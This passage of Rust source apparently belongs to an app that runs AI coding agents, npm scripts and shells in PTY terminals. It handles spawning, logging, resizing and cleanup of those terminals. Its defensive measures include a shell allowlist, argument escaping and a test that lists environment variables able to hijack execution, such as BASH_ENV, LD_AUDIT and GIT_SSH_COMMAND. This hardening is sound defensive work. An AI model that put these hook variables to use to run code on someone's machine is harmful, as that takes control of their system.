                    render_initial_prompt(cap, text, cfg!(target_os = "windows"), write_prompt_file)?;
                spawn_args.extend(args);
                Some(delivery)
            }
            (Some(text), None) if !text.trim().is_empty() => Some(PromptDelivery::Staged),
            _ => None,
        };

        // Spawn the agent binary directly so the process exits when it
        // finishes, allowing the terminal-finished event to fire for
        // notifications.
        #[cfg(target_os = "windows")]
        let mut cmd = {
            let mut c = CommandBuilder::new("cmd.exe");
            c.arg("/C");
            c.arg(&agent_binary);
            for arg in &spawn_args {
                c.arg(arg);
            }
            c
        };

        #[cfg(not(target_os = "windows"))]
        let mut cmd = {
            /// Shells allowed for PTY spawning on non-Windows platforms.
            const VALID_SHELLS: &[&str] = &[
                "/bin/bash", "/bin/sh", "/bin/zsh", "/bin/fish", "/bin/dash",
                "/usr/bin/bash", "/usr/bin/sh", "/usr/bin/zsh", "/usr/bin/fish", "/usr/bin/dash",
                "/usr/local/bin/bash", "/usr/local/bin/zsh", "/usr/local/bin/fish",
                "/opt/homebrew/bin/bash", "/opt/homebrew/bin/zsh", "/opt/homebrew/bin/fish",
            ];

            let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/bash".to_string());
            // Validate $SHELL against allowlist
            let shell = if VALID_SHELLS.contains(&shell.as_str()) {
                shell
            } else {
                "/bin/bash".to_string()
            };
            let mut c = CommandBuilder::new(&shell);
            // Build command string with shell-escaped args as defense-in-depth
            // (args are already validated against metacharacters above).
            // Single-quote the binary path so spaces in the path (e.g.
            // `/opt/my agent/x`) don't get tokenised. Any single quote inside
            // the path is escaped by closing the quote, injecting `\'`, and
            // reopening - the standard shell trick.
            let quoted_binary = format!("'{}'", agent_binary.replace('\'', r"'\''"));
            let mut full_cmd = quoted_binary;
            for arg in &spawn_args {
                full_cmd.push(' ');
                // Single-quote wrap each arg; escape embedded single quotes
                full_cmd.push('\'');
                for ch in arg.chars() {
                    if ch == '\'' {
                        full_cmd.push_str("'\\''");
                    } else {
                        full_cmd.push(ch);
                    }
                }
                full_cmd.push('\'');
            }
            c.arg("-lc");
            c.arg(&full_cmd);
            c
        };

        // Set working directory
        if !working_directory.is_empty() {
            cmd.cwd(&working_directory);
        }

        // Set environment variables (blocked keys already filtered out)
        configure_agent_environment(&mut cmd, &spec, &safe_env_vars);

        if let Some(url) = &status_relay_url {
            cmd.env(crate::status_line::URL_ENV, url);
        }

        // Bindings win over profile env vars with the same name.
        for (key, value) in &safe_secret_env {
            cmd.env(key, value);
        }

        // Claude Code is the only agent that speaks the OTel env-var protocol
        // we ship with. Codex ignores these, but injecting them is harmless -
        // still, we skip to keep the process env clean and to make the intent
        // obvious to future readers.
        if spec.kind == crate::config::AgentKind::Claude {
            if let Some(endpoint) = otel_endpoint.as_deref() {
                cmd.env("CLAUDE_CODE_ENABLE_TELEMETRY", "1");
                cmd.env("OTEL_METRICS_EXPORTER", "otlp");
                cmd.env("OTEL_EXPORTER_OTLP_PROTOCOL", "http/json");
                cmd.env("OTEL_EXPORTER_OTLP_METRICS_PROTOCOL", "http/json");
                cmd.env("OTEL_EXPORTER_OTLP_ENDPOINT", endpoint);
                cmd.env("OTEL_EXPORTER_OTLP_COMPRESSION", "none");
                // 3s export interval ≈ near-real-time without hammering (default 60s).
                cmd.env("OTEL_METRIC_EXPORT_INTERVAL", "3000");
                cmd.env("OTEL_METRICS_INCLUDE_SESSION_ID", "true");
                cmd.env("OTEL_RESOURCE_ATTRIBUTES", format!("terminal.id={}", id));
            }
        }

        // Spawn the command
        let child = pty_pair.slave.spawn_command(cmd)
            .map_err(|e| format!("Failed to spawn command: {}", e))?;

        let initial_input = initial_input_at(&prompt_delivery);
        let config = TerminalConfig {
            id: id.clone(),
            label,
            nickname,
            profile_id: None,
            working_directory,
            // Persist the *user-facing* args (without our injected resume
            // flags) so the next restore is free to re-decide.
            claude_args: if injected_len > 0 {
                claude_args.iter().skip(injected_len).cloned().collect()
            } else {
                claude_args.clone()
            },
            env_vars: safe_env_vars,
            created_at: Utc::now(),
            status: TerminalStatus::Running,
            color_tag,
            claude_session_id: if fork { None } else { resume_session_id },
            agent: spec.kind.clone(),
            credential_bindings,
            task: None,
            prompt_delivery,
            view_mode: ViewMode::Cli,
            legacy_insight_layer: false,
        };

        let mut reader = pty_pair.master.try_clone_reader()
            .map_err(|e| format!("Failed to clone reader: {}", e))?;
        let writer = pty_pair.master.take_writer()
            .map_err(|e| format!("Failed to take writer: {}", e))?;

        // Spawn reader thread
        let terminal_id = id.clone();
        let reader_handle = std::thread::spawn(move || {
            // 32 KB buffer - amortizes syscall overhead for high-throughput output
            // and reduces the number of IPC messages emitted to the frontend.
            let mut buf = [0u8; 32 * 1024];
            // Wrap the log file in a BufWriter so fs writes batch instead of
            // issuing one syscall per PTY chunk.
            let mut log_file = log_file_path.and_then(|path| {
                create_private_log_file(&path)
                    .map_err(|e| {
                        // Without this file the whole session transcript is
                        // silently unrecorded (history/summarize come up empty).
                        eprintln!("Failed to create log file: {}", e);
                        error_reporter::report_bg(
                            "session_log_create",
                            format!("Failed to create session log file: {}", e),
                        );
                    })
                    .ok()
                    .map(|f| BufWriter::with_capacity(64 * 1024, f))
            });
            let mut logged_bytes = 0u64;
            loop {
                match reader.read(&mut buf) {
                    Ok(0) => break,
                    Ok(n) => {
                        let data = buf[..n].to_vec();
                        // Write ANSI-stripped output to log file
                        let mut log_limit_reached = false;
                        if let Some(ref mut file) = log_file {
                            let stripped = strip_ansi_escapes::strip(&data);
                            let content_limit = MAX_SESSION_LOG_BYTES - SESSION_LOG_TRUNCATION_MARKER.len() as u64;
                            let remaining = content_limit.saturating_sub(logged_bytes) as usize;
                            if stripped.len() > remaining {
                                if remaining > 0 {
                                    let _ = file.write_all(&stripped[..remaining]);
                                }
                                let _ = file.write_all(SESSION_LOG_TRUNCATION_MARKER);
                                log_limit_reached = true;
                            } else if !stripped.is_empty() {
                                let _ = file.write_all(&stripped);
                                logged_bytes += stripped.len() as u64;
                            }
                        }
                        if log_limit_reached {
                            log_file.take();
                        }
                        if tx.blocking_send((terminal_id.clone(), data)).is_err() {
                            break;
                        }
                    }
                    Err(e) => {
                        // Normal close/teardown (esp. Windows ConPTY after the
                        // child is killed) surfaces as a read error rather than
                        // EOF - exit quietly, no banner, no telemetry.
                        if is_benign_close_error(&e) {
                            break;
                        }
                        eprintln!("Error reading from pty: {}", e);
                        // Capture so we hear about broken-mid-session terminals.
                        // report_bg (not report_blocking) so the user-visible
                        // error line below isn't delayed behind a network send.
                        // The 60s dedup window in the reporter collapses
                        // repeated identical errors.
                        error_reporter::report_bg("pty_reader_error", e.to_string());
                        let _ = tx.blocking_send((
                            terminal_id.clone(),
                            format!("\r\n[Error reading from terminal: {}]\r\n", e).into_bytes(),
                        ));
                        break;
                    }
                }
            }
            // Flush any pending buffered log writes before the thread exits.
            if let Some(ref mut file) = log_file {
                let _ = file.flush();
            }
        });

        self.terminals.insert(
            id.clone(),
            Terminal {
                config: config.clone(),
                pty_pair,
                writer: std::sync::Arc::new(tokio::sync::Mutex::new(writer)),
                child,
                reader_handle: Some(reader_handle),
                last_input_at: initial_input,
            },
        );
        if let Some(guard) = hook_guard {
            guard.disarm(); // registered: close / exit revokes from here on
        }
        if let Some(guard) = planner_guard {
            guard.disarm(); // same: close / exit revoke the planner
        }

        Ok(config)
    }

    /// Spawn a PTY running `npm run <script>` in the given working directory.
    /// Used by the package.json scripts runner. Reuses the same reader thread
    /// plumbing as `create_terminal` so frontend handling is unchanged.
    pub fn create_script_terminal(
        &mut self,
        label: String,
        working_directory: String,
        script_name: String,
        tx: mpsc::Sender<(String, Vec<u8>)>,
    ) -> Result<TerminalConfig, String> {
        // npm script names come from package.json keys but the user picks them
        // via UI, so reject any shell metacharacter as defense-in-depth.
        if script_name.is_empty() || script_name.contains(Self::SHELL_METACHARACTERS) {
            return Err(error_reporter::user_err(format!(
                "Invalid script name: '{}'",
                script_name
            )));
        }

        let pty_system = native_pty_system();
        let pty_pair = pty_system
            .openpty(PtySize {
                rows: 30,
                cols: 120,
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(|e| format!("Failed to open pty: {}", e))?;

        #[cfg(target_os = "windows")]
        let cmd = {
            let mut c = CommandBuilder::new("cmd.exe");
            c.arg("/C");
            c.arg("npm");
            c.arg("run");
            c.arg(&script_name);
            c
        };

        #[cfg(not(target_os = "windows"))]
        let cmd = {
            const VALID_SHELLS: &[&str] = &[
                "/bin/bash", "/bin/sh", "/bin/zsh", "/bin/fish", "/bin/dash",
                "/usr/bin/bash", "/usr/bin/sh", "/usr/bin/zsh", "/usr/bin/fish", "/usr/bin/dash",
                "/usr/local/bin/bash", "/usr/local/bin/zsh", "/usr/local/bin/fish",
                "/opt/homebrew/bin/bash", "/opt/homebrew/bin/zsh", "/opt/homebrew/bin/fish",
            ];
            let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/bash".to_string());
            let shell = if VALID_SHELLS.contains(&shell.as_str()) { shell } else { "/bin/bash".to_string() };
            let mut c = CommandBuilder::new(&shell);
            // Single-quote the script name as defense-in-depth (already validated above).
            let mut full = String::from("npm run '");
            for ch in script_name.chars() {
                if ch == '\'' { full.push_str("'\\''"); } else { full.push(ch); }
            }
            full.push('\'');
            c.arg("-lc");
            c.arg(&full);
            c
        };

        let mut cmd = cmd;
        apply_utf8_locale(&mut cmd, &HashMap::new());
        if !working_directory.is_empty() {
            cmd.cwd(&working_directory);
        }

        let child = pty_pair.slave.spawn_command(cmd)
            .map_err(|e| format!("Failed to spawn npm run {}: {}", script_name, e))?;

        let id = Uuid::new_v4().to_string();
        let config = TerminalConfig {
            id: id.clone(),
            label,
            nickname: Some(format!("npm run {}", script_name)),
            profile_id: None,
            working_directory,
            // Reuse claude_args to carry the script command - simplest fit for
            // restore / session history without adding another schema field.
            claude_args: vec!["__script__".into(), script_name.clone()],
            env_vars: HashMap::new(),
            created_at: Utc::now(),
            status: TerminalStatus::Running,
            color_tag: None,
            claude_session_id: None,
            agent: crate::config::AgentKind::Claude,
            credential_bindings: Vec::new(),
            task: None,
            prompt_delivery: None,
            view_mode: ViewMode::Cli,
            legacy_insight_layer: false,
        };

        let mut reader = pty_pair.master.try_clone_reader()
            .map_err(|e| format!("Failed to clone reader: {}", e))?;
        let writer = pty_pair.master.take_writer()
            .map_err(|e| format!("Failed to take writer: {}", e))?;

        let terminal_id = id.clone();
        let reader_handle = std::thread::spawn(move || {
            let mut buf = [0u8; 32 * 1024];
            loop {
                match reader.read(&mut buf) {
                    Ok(0) => break,
                    Ok(n) => {
                        let data = buf[..n].to_vec();
                        if tx.blocking_send((terminal_id.clone(), data)).is_err() { break; }
                    }
                    Err(e) => {
                        // Quiet exit on normal close teardown (see the claude
                        // reader above); only surface genuine mid-session errors.
                        if is_benign_close_error(&e) {
                            break;
                        }
                        error_reporter::report_bg(
                            "pty_reader_error",
                            format!("script terminal: {}", e),
                        );
                        let _ = tx.blocking_send((
                            terminal_id.clone(),
                            format!("\r\n[Error: {}]\r\n", e).into_bytes(),
                        ));
                        break;
                    }
                }
            }
        });

        self.terminals.insert(
            id.clone(),
            Terminal {
                config: config.clone(),
                pty_pair,
                writer: std::sync::Arc::new(tokio::sync::Mutex::new(writer)),
                child,
                reader_handle: Some(reader_handle),
                last_input_at: None,
            },
        );

        Ok(config)
    }

    /// Spawn an interactive shell at `working_directory`. No `claude`, no
    /// `npm run` - just a plain shell the user can drive (run scripts, hit
    /// Ctrl+C to stop them, etc.). Reuses the same PTY/reader plumbing so
    /// `write_to_terminal` and `terminal-output` events Just Work.
    pub fn create_shell_terminal(
        &mut self,
        label: String,
        working_directory: String,
        tx: mpsc::Sender<(String, Vec<u8>)>,
    ) -> Result<TerminalConfig, String> {
        let pty_system = native_pty_system();
        let pty_pair = pty_system
            .openpty(PtySize {
                rows: 30,
                cols: 120,
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(|e| format!("Failed to open pty: {}", e))?;

        #[cfg(target_os = "windows")]
        let cmd = {
            // ComSpec is whatever the user has set as their shell - typically
            // cmd.exe but could be PowerShell. Without /C the shell stays
            // interactive.
            let exe = std::env::var("ComSpec").unwrap_or_else(|_| "cmd.exe".to_string());
            CommandBuilder::new(exe)
        };

        #[cfg(not(target_os = "windows"))]
        let cmd = {
            const VALID_SHELLS: &[&str] = &[
                "/bin/bash", "/bin/sh", "/bin/zsh", "/bin/fish", "/bin/dash",
                "/usr/bin/bash", "/usr/bin/sh", "/usr/bin/zsh", "/usr/bin/fish", "/usr/bin/dash",
                "/usr/local/bin/bash", "/usr/local/bin/zsh", "/usr/local/bin/fish",
                "/opt/homebrew/bin/bash", "/opt/homebrew/bin/zsh", "/opt/homebrew/bin/fish",
            ];
            let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/bash".to_string());
            let shell = if VALID_SHELLS.contains(&shell.as_str()) { shell } else { "/bin/bash".to_string() };
            let mut c = CommandBuilder::new(&shell);
            // Login + interactive so the user gets their normal prompt.
            c.arg("-li");
            c
        };

        let mut cmd = cmd;
        apply_utf8_locale(&mut cmd, &HashMap::new());
        if !working_directory.is_empty() {
            cmd.cwd(&working_directory);
        }

        let child = pty_pair.slave.spawn_command(cmd)
            .map_err(|e| format!("Failed to spawn shell: {}", e))?;

        let id = Uuid::new_v4().to_string();
        let config = TerminalConfig {
            id: id.clone(),
            label,
            nickname: None,
            profile_id: None,
            working_directory,
            // Tag this terminal so persistence/restore can recognise it as a
            // plain shell - same trick create_script_terminal uses.
            claude_args: vec!["__shell__".into()],
            env_vars: HashMap::new(),
            created_at: Utc::now(),
            status: TerminalStatus::Running,
            color_tag: None,
            claude_session_id: None,
            agent: crate::config::AgentKind::Claude,
            credential_bindings: Vec::new(),
            task: None,
            prompt_delivery: None,
            view_mode: ViewMode::Cli,
            legacy_insight_layer: false,
        };

        let mut reader = pty_pair.master.try_clone_reader()
            .map_err(|e| format!("Failed to clone reader: {}", e))?;
        let writer = pty_pair.master.take_writer()
            .map_err(|e| format!("Failed to take writer: {}", e))?;

        let terminal_id = id.clone();
        let reader_handle = std::thread::spawn(move || {
            let mut buf = [0u8; 32 * 1024];
            loop {
                match reader.read(&mut buf) {
                    Ok(0) => break,
                    Ok(n) => {
                        let data = buf[..n].to_vec();
                        if tx.blocking_send((terminal_id.clone(), data)).is_err() { break; }
                    }
                    Err(e) => {
                        // Quiet exit on normal close teardown (see the claude
                        // reader above); only surface genuine mid-session errors.
                        if is_benign_close_error(&e) {
                            break;
                        }
                        error_reporter::report_bg(
                            "pty_reader_error",
                            format!("shell terminal: {}", e),
                        );
                        let _ = tx.blocking_send((
                            terminal_id.clone(),
                            format!("\r\n[Error: {}]\r\n", e).into_bytes(),
                        ));
                        break;
                    }
                }
            }
        });

        self.terminals.insert(
            id.clone(),
            Terminal {
                config: config.clone(),
                pty_pair,
                writer: std::sync::Arc::new(tokio::sync::Mutex::new(writer)),
                child,
                reader_handle: Some(reader_handle),
                last_input_at: None,
            },
        );

        Ok(config)
    }

    /// Silent no-op when the id is no longer in the map. xterm.js can dispatch
    /// a final keystroke after `close_terminal` removes the entry, and surfacing
    /// that as `Err("Terminal not found")` produced a flood of telemetry events
    /// plus a frontend UnhandledRejection from the resize observer's callback -
    /// see error fingerprints 599c11f8 / 808a0ce1.
    ///
    /// Also a no-op once the terminal is Stopped: the tab stays open for
    /// scrollback after the child exits, so keystrokes keep arriving while the
    /// ConPTY pipe is dead - writing there fails with os error 232 ("the pipe
    /// is being closed", fingerprint 6c5825d1). A BrokenPipe error while still
    /// Running is the same exit, one tick before the reader thread flips the
    /// status - mark it Stopped and swallow it.
    pub fn prepare_write(&mut self, id: &str) -> Option<TerminalWriter> {
        let terminal = self.terminals.get_mut(id)?;
        if matches!(terminal.config.status, TerminalStatus::Stopped | TerminalStatus::Error) {
            return None;
        }
        terminal.last_input_at = Some(std::time::Instant::now());
        Some(terminal.writer.clone())
    }

    #[cfg(test)]
    pub fn write(&mut self, id: &str, data: &[u8]) -> Result<(), String> {
        let Some(writer) = self.prepare_write(id) else { return Ok(()) };
        let result = write_bytes(&mut **writer.blocking_lock(), data);
        self.finish_write(id, result)
    }

    pub fn finish_write(&mut self, id: &str, result: std::io::Result<()>) -> Result<(), String> {
        match result {
            Ok(()) => Ok(()),
            Err(e) if e.kind() == std::io::ErrorKind::BrokenPipe => {
                if let Some(terminal) = self.terminals.get_mut(id) {
                    terminal.config.status = TerminalStatus::Stopped;
                }
                Ok(())
            }
            Err(e) => Err(format!("Failed to write to terminal: {}", e)),
        }
    }

    /// Silent no-op when the id is no longer in the map. The ResizeObserver in
    /// TerminalView fires once more after the close_terminal call removes the
    /// entry; we don't want that race to produce an error report.
    ///
    /// Also a no-op once the terminal is Stopped: resizing a dead ConPTY fails
    /// with HRESULT 0x800700E8 ("the pipe is being closed") when the window is
    /// resized while a finished tab is showing scrollback - fingerprints
    /// 3a3f899b / 590a2e40.
    pub fn resize(&mut self, id: &str, cols: u16, rows: u16) -> Result<(), String> {
        let Some(terminal) = self.terminals.get_mut(id) else {
            return Ok(());
        };
        if matches!(terminal.config.status, TerminalStatus::Stopped | TerminalStatus::Error) {
            return Ok(());
        }
        // DIAG(pty-size): remove after burn-in bug is resolved.
        eprintln!(
            "[pty-size] {} resize id={} cols={} rows={}",
            Utc::now().format("%H:%M:%S%.3f"),
            id,
            cols,
            rows
        );
        terminal
            .pty_pair
            .master
            .resize(PtySize {
                rows,
                cols,
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(|e| format!("Failed to resize: {}", e))?;
        Ok(())
    }

    pub fn close(&mut self, id: &str) -> Result<(), String> {
        crate::terminal_output::close(id);
        if let Some(mut terminal) = self.terminals.remove(id) {
            // Kill the child process first. On Windows a ConPTY read can block
            // indefinitely even after the writer/PTY is dropped, so EOF alone
            // is not guaranteed - the reader thread (and the process itself)
            // would leak. Killing the child forces the read to unblock so the
            // thread exits.
            let _ = terminal.child.kill();
            // Move the child + reader handle onto a detached reaper thread so
            // wait() actually runs (avoids Unix zombies) and the reader thread
            // completes before app exit (avoids leaked JoinHandles). Bounded
            // so a stuck reader can't keep the reaper alive forever.
            reap_terminal(terminal.child, terminal.reader_handle.take());
        }
        Ok(())
    }

    /// PID of the session's top process (the shell wrapping the agent), only
    /// while it is still running: once it exited (and may have been reaped)
    /// the PID can belong to an unrelated process, which must never be killed.
    pub fn live_process_id(&mut self, id: &str) -> Option<u32> {
        let terminal = self.terminals.get_mut(id)?;
        match terminal.child.try_wait() {
            Ok(None) => terminal.child.process_id(),
            _ => None,
        }
    }

    pub fn close_all(&mut self) {
        // Kill every child so their reader threads unblock, move each to a
        // reaper, and clear. On app shutdown the reapers race the process
        // exit - bounded joins mean we don't hang the shutdown.
        let drained: Vec<Terminal> = self.terminals.drain().map(|(_, t)| t).collect();
        for mut terminal in drained {
            crate::terminal_output::close(&terminal.config.id);
            let _ = terminal.child.kill();
            reap_terminal(terminal.child, terminal.reader_handle.take());
        }
    }

    pub fn get_all_configs(&self) -> Vec<TerminalConfig> {
        self.terminals.values().map(|t| t.config.clone()).collect()
    }

    pub fn update_label(&mut self, id: &str, label: String) -> Result<(), String> {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.label = label;
            Ok(())
        } else {
            // Close-race condition, not a defect: keep surfacing to the UI
            // but skip telemetry.
            Err(error_reporter::user_err("Terminal not found"))
        }
    }

    // (See `reap_terminal` free function below.)

    /// Nonblocking exit observation. EOF can precede process termination, so
    /// callers may retry without holding the manager lock between attempts.
    pub fn try_exit_code(&mut self, id: &str) -> Result<Option<u32>, String> {
        match self.terminals.get_mut(id) {
            Some(terminal) => terminal.child.try_wait()
                .map(|status| status.map(|status| status.exit_code()))
                .map_err(|err| err.to_string()),
            None => Ok(None), // The user may have closed the tab already.
        }
    }

    pub fn update_status(&mut self, id: &str, status: TerminalStatus) -> Result<(), String> {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.status = status;
            Ok(())
        } else {
            Err(error_reporter::user_err("Terminal not found"))
        }
    }

    pub fn set_view_mode(&mut self, id: &str, mode: ViewMode) -> Result<(), String> {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.view_mode = mode;
            Ok(())
        } else {
            Err(error_reporter::user_err("Terminal not found"))
        }
    }

    pub fn update_nickname(&mut self, id: &str, nickname: String) -> Result<(), String> {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.nickname = Some(nickname);
            Ok(())
        } else {
            Err(error_reporter::user_err("Terminal not found"))
        }
    }

    /// Attach the detected Claude session id to a live terminal. Silent
    /// no-op when the terminal has already been closed - detection races
    /// the user, and a stale write here shouldn't surface as an error.
    pub fn set_task(&mut self, id: &str, task: Option<crate::tasks::TaskInfo>) {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.task = task;
        }
    }

    pub fn update_claude_session_id(&mut self, id: &str, session_id: String) {
        if let Some(terminal) = self.terminals.get_mut(id) {
            terminal.config.claude_session_id = Some(session_id);
        }
    }
}

/// Detached cleanup for a closed terminal.
///
/// Historically `close()` killed the child but never `wait()`ed it and
/// dropped the reader `JoinHandle` without joining - on Unix this left
/// zombies; on Windows a stuck reader thread outlived the tab. Move the
/// remaining teardown onto its own thread so the caller (holding the
/// TerminalManager mutex) returns immediately, and cap the joins so a
/// pathological reader can't keep the process alive on shutdown.
fn reap_terminal(
    mut child: Box<dyn Child + Send + Sync>,
    reader_handle: Option<JoinHandle<()>>,
) {
    std::thread::spawn(move || {
        // wait() reaps the process on Unix and returns the exit status on
        // Windows. Errors are expected on already-dead children - just drop.
        let _ = child.wait();
        if let Some(h) = reader_handle {
            // Join with a short deadline so a wedged read (Windows ConPTY
            // pathological case) doesn't keep this thread alive forever.
            // We give the reader 2s to notice EOF/kill and then detach.
            let start = std::time::Instant::now();
            const JOIN_DEADLINE: std::time::Duration = std::time::Duration::from_secs(2);
            while !h.is_finished() {
                if start.elapsed() > JOIN_DEADLINE {
                    // Detach: dropping JoinHandle leaks the OS thread, but the
                    // process is either single-terminal-closing (rare) or
                    // shutting down (thread dies with process). Both are fine.
                    return;
                }
                std::thread::sleep(std::time::Duration::from_millis(20));
            }
            let _ = h.join();
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn blocked_env_names_cover_exec_hooks_and_prefix_families() {
        for name in [
            "PATH", "path", "BASH_ENV", "PYTHONSTARTUP", "NODE_PATH", "JAVA_TOOL_OPTIONS",
            "GIT_SSH_COMMAND", "GIT_CONFIG_COUNT", "GIT_CONFIG_KEY_0", "git_external_diff",
            "npm_config_script_shell", "LD_AUDIT", "DYLD_FRAMEWORK_PATH",
        ] {
            assert!(TerminalManager::is_blocked_env_name(name), "{name} should be blocked");
        }
        for name in ["ANTHROPIC_API_KEY", "OPENAI_BASE_URL", "CLAUDE_CODE_NO_FLICKER", "MY_GITHUB_ORG", "LANG"] {
            assert!(!TerminalManager::is_blocked_env_name(name), "{name} should be allowed");
        }
    }

    /// A blank env row (or a NUL) made CreateProcessW fail every spawn with
    /// os error 87 (report 0a67e3d35c923aef, 1.42.8, Windows).
    #[test]
    fn env_entries_windows_cannot_spawn_with_are_dropped() {
        assert!(TerminalManager::is_spawnable_env("ANTHROPIC_MODEL", "claude-opus-5-5"));
        assert!(TerminalManager::is_spawnable_env("EMPTY_VALUE_OK", ""));
        assert!(!TerminalManager::is_spawnable_env("", "x"));
        assert!(!TerminalManager::is_spawnable_env("  ", "x"));
        assert!(!TerminalManager::is_spawnable_env("A=B", "x"));
        assert!(!TerminalManager::is_spawnable_env("FOO", "a\0b"));
        assert!(!TerminalManager::is_spawnable_env("F\0O", "x"));
    }

    /// macOS GUI apps get no LANG; without a UTF-8 locale pbcopy / pbpaste in
    /// the session turn "données" into "donn√©es" (MacRoman).
    #[test]
    fn utf8_lang_follows_the_system_locale_only_when_no_locale_is_set() {
        let unset = |_: &str| false;
        let all = |_: &str| true;
        assert_eq!(utf8_lang_to_set(unset, Some("fr_FR"), all).as_deref(), Some("fr_FR.UTF-8"));
        // region override suffix is dropped
        assert_eq!(utf8_lang_to_set(unset, Some("en_GB@rg=frzzzz"), all).as_deref(), Some("en_GB.UTF-8"));
        // unknown, malformed or region-less locales fall back
        assert_eq!(utf8_lang_to_set(unset, Some("fr_FR"), |_| false).as_deref(), Some("en_US.UTF-8"));
        assert_eq!(utf8_lang_to_set(unset, Some("fr"), all).as_deref(), Some("en_US.UTF-8"));
        assert_eq!(utf8_lang_to_set(unset, Some("zh-Hans_CN"), all).as_deref(), Some("en_US.UTF-8"));
        assert_eq!(utf8_lang_to_set(unset, Some("../x_YY"), all).as_deref(), Some("en_US.UTF-8"));
        assert_eq!(utf8_lang_to_set(unset, None, all).as_deref(), Some("en_US.UTF-8"));
        // any locale variable already set (app env or profile) wins
        for key in ["LANG", "LC_ALL", "LC_CTYPE"] {
            assert_eq!(utf8_lang_to_set(|k: &str| k == key, Some("fr_FR"), all), None, "{key}");
        }
    }

    #[test]
    fn flag_and_value_typed_on_one_line_become_two_args() {
        let s = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();
        assert_eq!(
            split_flag_value_lines(s(&["--model claude-opus-5-5", "--verbose"])),
            s(&["--model", "claude-opus-5-5", "--verbose"])
        );
        // The value keeps inner spaces; extra padding is trimmed.
        assert_eq!(
            split_flag_value_lines(s(&["  --append-system-prompt  be brief  "])),
            s(&["--append-system-prompt", "be brief"])
        );
        // Untouched: `=` forms, bare values on their own line, plain flags.
        assert_eq!(
            split_flag_value_lines(s(&["--settings=a b", "/Users/me/My Project", "--model", "sonnet[1m]"])),
            s(&["--settings=a b", "/Users/me/My Project", "--model", "sonnet[1m]"])
        );
    }

    /// Regression test for #70: Claude Code only turns on terminal mouse
    /// reporting in its fullscreen renderer, so forcing the classic renderer
    /// (`CLAUDE_CODE_NO_FLICKER=0`) silently broke clicking permission-prompt
    /// options. Agentrium must not pick a renderer on the user's behalf; only
    /// an explicit profile/session value may set the variable.
    #[test]
    fn claude_renderer_choice_is_left_to_claude_unless_profile_env_sets_it() {
        use crate::config::AgentKind;
        let claude_spec = crate::agents::builtin_spec(&AgentKind::Claude).unwrap();
        let codex_spec = crate::agents::builtin_spec(&AgentKind::Codex).unwrap();

        let mut cmd = CommandBuilder::new("claude");
        cmd.env_remove("CLAUDE_CODE_NO_FLICKER");
        configure_agent_environment(&mut cmd, &claude_spec, &HashMap::new());
        assert!(
            cmd.get_env("CLAUDE_CODE_NO_FLICKER").is_none(),
            "Agentrium must not inject CLAUDE_CODE_NO_FLICKER for Claude (#70)"
        );

        let overrides = HashMap::from([("CLAUDE_CODE_NO_FLICKER".to_string(), "0".to_string())]);
        configure_agent_environment(&mut cmd, &claude_spec, &overrides);
        assert_eq!(cmd.get_env("CLAUDE_CODE_NO_FLICKER"), Some(std::ffi::OsStr::new("0")));

        let mut other = CommandBuilder::new("codex");
        other.env_remove("CLAUDE_CODE_NO_FLICKER");
        configure_agent_environment(&mut other, &codex_spec, &HashMap::new());
        assert!(other.get_env("CLAUDE_CODE_NO_FLICKER").is_none());
    }

    #[test]
    fn agents_never_inherit_a_parent_claude_session() {
        let spec = crate::agents::builtin_spec(&crate::config::AgentKind::Claude).unwrap();
        let mut cmd = CommandBuilder::new("claude");
        cmd.env("CLAUDE_CODE_CHILD_SESSION", "1");
        cmd.env("CLAUDECODE", "1");
        cmd.env("PATH_KEEP", "x");
        configure_agent_environment(&mut cmd, &spec, &HashMap::new());
        assert!(cmd.get_env("CLAUDE_CODE_CHILD_SESSION").is_none());
        assert!(cmd.get_env("CLAUDECODE").is_none());
        assert_eq!(cmd.get_env("PATH_KEEP"), Some(std::ffi::OsStr::new("x")));
    }

    /// Writer that fails every write the way a dead ConPTY pipe does on
    /// Windows (os error 232 maps to ErrorKind::BrokenPipe).
    struct BrokenPipeWriter;

    impl Write for BrokenPipeWriter {
        fn write(&mut self, _buf: &[u8]) -> std::io::Result<usize> {
            Err(std::io::Error::new(
                std::io::ErrorKind::BrokenPipe,
                "The pipe is being closed. (os error 232)",
            ))
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }

    fn insert_test_terminal(
        mgr: &mut TerminalManager,
        id: &str,
        status: TerminalStatus,
        writer: Box<dyn Write + Send>,
    ) {
        insert_test_terminal_with_exit_code(mgr, id, status, writer, 0);
    }

    fn insert_test_terminal_with_exit_code(
        mgr: &mut TerminalManager,
        id: &str,
        status: TerminalStatus,
        writer: Box<dyn Write + Send>,
        exit_code: u32,
    ) {
        let pty_pair = native_pty_system()
            .openpty(PtySize { rows: 30, cols: 120, pixel_width: 0, pixel_height: 0 })
            .expect("openpty failed in test");
        // Use a real exited process without a ConPTY handshake. The PTY pair
        // still exercises resize behavior, while exit-status tests don't need
        // a terminal emulator to answer Windows cursor-position requests.
        #[cfg(target_os = "windows")]
        let cmd = {
            use std::os::windows::process::CommandExt;
            let mut c = std::process::Command::new("cmd.exe");
            c.creation_flags(0x08000000); // CREATE_NO_WINDOW
            c.arg("/D");
            c.arg("/C");
            c.arg(format!("exit {}", exit_code));
            c
        };
        #[cfg(not(target_os = "windows"))]
        let cmd = {
            let mut c = std::process::Command::new("sh");
            c.arg("-c");
            c.arg(format!("exit {}", exit_code));
            c
        };
        let mut cmd = cmd;
        let mut child = cmd.spawn().expect("spawn test child failed");
        child.wait().expect("wait for test child failed");
        let child: Box<dyn Child + Send + Sync> = Box::new(child);
        mgr.terminals.insert(
            id.to_string(),
            Terminal {
                config: TerminalConfig {
                    id: id.to_string(),
                    label: "test".to_string(),
                    nickname: None,
                    profile_id: None,
                    working_directory: String::new(),
                    claude_args: vec![],
                    env_vars: HashMap::new(),
                    created_at: Utc::now(),
                    status,
